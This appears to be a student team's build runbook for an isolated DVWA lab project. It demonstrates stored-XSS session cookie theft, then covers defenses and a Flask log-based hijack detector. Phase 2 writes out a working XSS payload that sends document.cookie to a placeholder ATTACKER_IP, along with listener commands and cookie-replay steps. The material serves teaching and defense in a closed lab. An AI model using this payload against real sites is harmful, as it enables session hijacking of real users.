# Build Runbook — start here

**Default path:** DVWA target, 4-person team, \~5 working days. Each phase ends in a checkpoint — don't move on until it passes. If you'd rather build a custom vulnerable app instead of DVWA, tell me and I'll swap Phases 1–3.

## Phase 0 — Prep (\~1 hour)

- [ ] Install VirtualBox (or VMware) on each build machine.
- [ ] Download the Kali Linux VirtualBox image from kali.org and import it.
- [ ] Decide target hosting: fastest is DVWA in Docker on a second small Linux VM (e.g. Ubuntu). Keep attacker and victim as **separate VMs** so the "two machines" story is real.

*Checkpoint:* Kali boots and you can open a terminal.

## Phase 1 — Stand up the isolated lab (\~2 hours)

1. In VirtualBox, create a **Host-Only** or **Internal Network** adapter and attach both VMs to it. Turn off NAT/bridged for the demo so nothing reaches the internet.
2. On the victim VM, install Docker and run DVWA:

   ```
   sudo apt update && sudo apt install -y docker.io
   sudo docker run -d -p 80:80 vulnerables/web-dvwa
   ```
3. From Kali's browser, open `http://VICTIM_IP/`, run DVWA's `setup.php` → **Create / Reset Database**, then log in as `admin` / `password`.
4. DVWA → **DVWA Security** → set to **Low**.
5. Record both IPs (`ip a`): `VICTIM_IP` and `ATTACKER_IP` (Kali).

*Checkpoint:* from Kali you can log into DVWA on the victim VM.

## Phase 2 — Build Attack A: XSS cookie theft (\~half a day)

1. On Kali, start a listener to catch the cookie:

   ```
   python3 -m http.server 8000      # simplest: prints each request line
   # or:  nc -lvnp 8000              # raw capture
   ```
2. In DVWA open **XSS (Stored)** and submit the beacon payload in the Message box (the Name field is length-limited — raise its maxlength in DevTools if needed):

   ```
   <script>new Image().src="http://ATTACKER_IP:8000/?c="+document.cookie</script>
   ```
3. Trigger as the victim: in the victim browser (logged into DVWA), load the Stored-XSS page. The script fires automatically.
4. On Kali, the listener prints a request containing `PHPSESSID=...` — the stolen cookie.
5. Replay it: in the attacker browser, use a Cookie-Editor extension (or DevTools → Application → Cookies) to set `PHPSESSID` to the stolen value for the DVWA site, then reload.
6. Prove it: open a page that needs the session — you're in as the victim.

*Checkpoint:* you reach an authenticated DVWA page using only the stolen cookie, no password. **Record the backup video now.**

## Phase 3 — Build the defense (\~half a day)

1. Enable `HttpOnly` so JavaScript can't read the cookie — set `session.cookie_httponly = 1` in the container's `php.ini` and restart Apache/the container. (DVWA's higher security levels show the same fix in code.)
2. Re-run Phase 2 steps 2–4: `document.cookie` no longer contains `PHPSESSID` and the listener catches nothing. Screenshot the empty result.
3. Tie each remaining fix to its attack: `Secure` + HTTPS → sniffing; `SameSite` → CSRF; `session_regenerate_id()` → fixation.
4. Detection: open the Apache access log and show the victim's session ID appearing from `ATTACKER_IP` — the "same session, two IPs" tell.

*Checkpoint:* the exact attack from Phase 2 now fails, and you have before/after screenshots.

## Phase 4 — Build SessionGuard: detection + dashboard (\~1.5 days)

**4a. Log the session cookie** so the detector has data. On the victim VM, add this to the DVWA Apache site config, then restart Apache:

```
LogFormat "%a|%{Cookie}i|%{User-Agent}i" sg
CustomLog /var/log/apache2/dvwa_sg.log sg
```

Re-run the attack so the log holds the victim's and attacker's requests for the same `PHPSESSID`.

**4b. Install Flask** on the analyst machine:

```
pip install flask
mkdir sessionguard && cd sessionguard
```

**4c. Detection engine + dashboard** — save as `sessionguard.py`:

```python
import re
from flask import Flask, jsonify, render_template_string

LOG = "/var/log/apache2/dvwa_sg.log"
app = Flask(__name__)

DASH = """
<!doctype html><html><head>
<link href="bootstrap.min.css" rel="stylesheet"></head>
<body class="p-4"><h3>SessionGuard</h3>
{% for a in alerts %}<div class="alert alert-danger py-1">{{ a }}</div>{% endfor %}
<table class="table table-sm"><tr><th>Session</th><th>IP</th><th>User-Agent</th></tr>
{% for s, ip, ua in rows %}<tr><td>{{ s[:10] }}</td><td>{{ ip }}</td><td>{{ ua[:40] }}</td></tr>{% endfor %}
</table></body></html>
"""

def events():
    rows = []
    for line in open(LOG, errors="ignore"):
        p = line.rstrip().split("|")
        if len(p) < 3:
            continue
        m = re.search(r"PHPSESSID=([a-z0-9]+)", p[1])
        if m:
            rows.append((m.group(1), p[0], p[2]))
    return rows

def detect(rows):
    by = {}
    for sid, ip, ua in rows:
        d = by.setdefault(sid, {"ips": set(), "uas": set()})
        d["ips"].add(ip); d["uas"].add(ua)
    out = []
    for sid, d in by.items():
        if len(d["ips"]) > 1:
            out.append("[HIJACK] session %s from %d IPs: %s" % (sid[:10], len(d["ips"]), ", ".join(d["ips"])))
        if len(d["uas"]) > 1:
            out.append("[HIJACK] session %s changed User-Agent" % sid[:10])
    return out

@app.route("/api/alerts")
def api():
    return jsonify(detect(events()))

@app.route("/")
def dash():
    rows = events()
    return render_template_string(DASH, rows=rows, alerts=detect(rows))

if __name__ == "__main__":
    app.run(port=5000)
```

**4d. Run it:**

```
python3 sessionguard.py   # open http://127.0.0.1:5000
```

The lab is offline, so download `bootstrap.min.css` once and drop it beside the script (or run the dashboard on a machine with internet). Chart.js is optional — the red alert list and table are the core.

**4e. The money shot:** run SessionGuard right after the live attack — it flags the exact `PHPSESSID` you stole as "seen from 2 IPs." Attack → defense → detection, closed.

*Checkpoint:* SessionGuard raises the hijack alert automatically from the real lab log.

## Phase 5 — Package & rehearse (\~1 day)

- [ ] Finalize the backup video (full attack → defense).
- [ ] Build the slides (theory + setup + attack→fix mapping).
- [ ] Write the report (steps + screenshots + references).
- [ ] Timed dry-run with speaking order assigned (plan tab, section 9).

*Checkpoint:* a clean 15–20 min run with the backup video ready.

## Do these three things right now

1. Everyone: install VirtualBox + import Kali (Phase 0).
2. One person: stand up DVWA in Docker and confirm login (Phase 1).
3. Attacker + Victim: steal the cookie once (Phase 2) — the moment that proves the whole project works.
